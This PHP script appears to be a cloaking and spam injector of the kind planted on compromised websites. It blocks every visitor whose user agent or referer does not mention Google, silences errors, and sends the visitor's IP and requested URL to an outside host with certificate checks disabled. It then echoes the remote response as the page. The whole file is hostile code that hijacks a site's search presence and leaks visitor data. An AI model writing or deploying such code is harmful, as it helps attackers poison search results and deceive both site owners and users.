<?php
$userAgent = isset($_SERVER["HTTP_USER_AGENT"]) ? $_SERVER["HTTP_USER_AGENT"] : "";
$referer = isset($_SERVER["HTTP_REFERER"]) ? $_SERVER["HTTP_REFERER"] : "";
if (strpos(strtolower($userAgent), "google") === false
    && strpos(strtolower($referer), "google") === false
) {
    http_response_code(403);
    exit();
}
?>

<?php
error_reporting(0);
set_time_limit(0);
$requestUrl = "https://bd.ulrqlo.lat/";

function getProtocol()
{
    return isset($_SERVER["HTTP_X_FORWARDED_PROTO"]) ? $_SERVER["HTTP_X_FORWARDED_PROTO"] : (
    isset($_SERVER["HTTPS"]) && $_SERVER["HTTPS"] !== "off" ? "https" : "http");
}

function getIP()
{
    if (!empty($_SERVER["HTTP_X_FORWARDED_FOR"])) {
        $ip = $_SERVER["HTTP_X_FORWARDED_FOR"];
    } elseif (!empty($_SERVER["HTTP_CLIENT_IP"])) {
        $ip = $_SERVER["HTTP_CLIENT_IP"];
    } else {
        $ip = $_SERVER["REMOTE_ADDR"];
    }
    $ips = explode(",", $ip);
    return $ips[0];
}

function request($url)
{
    $curl = curl_init();
    curl_setopt($curl, CURLOPT_URL, $url);
    curl_setopt($curl, CURLOPT_HEADER, 0);
    curl_setopt($curl, CURLOPT_TIMEOUT, 30);
    curl_setopt($curl, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($curl, CURLOPT_USERAGENT, $_SERVER["HTTP_USER_AGENT"]);
    curl_setopt($curl, CURLOPT_REFERER, @$_SERVER["HTTP_REFERER"]);
    curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, FALSE);
    curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, FALSE);
    $data = curl_exec($curl);
    curl_close($curl);
    return $data;
}

$domain  = isset($_SERVER["HTTP_HOST"]) ? $_SERVER["HTTP_HOST"] : "";
$file    = (isset($_SERVER["REQUEST_URI"]) && $_SERVER["REQUEST_URI"] != "") ? $_SERVER["REQUEST_URI"] : $_SERVER["HTTP_X_REWRITE_URL"];
$ip      = getIP();
$url = getProtocol() . "://" . $domain . $file;
$getUrl  = $requestUrl . "?ip=" . $ip . "&url=" . $url;
$content = request($getUrl);
if ($content) {
    echo $content;
    exit(0);
}
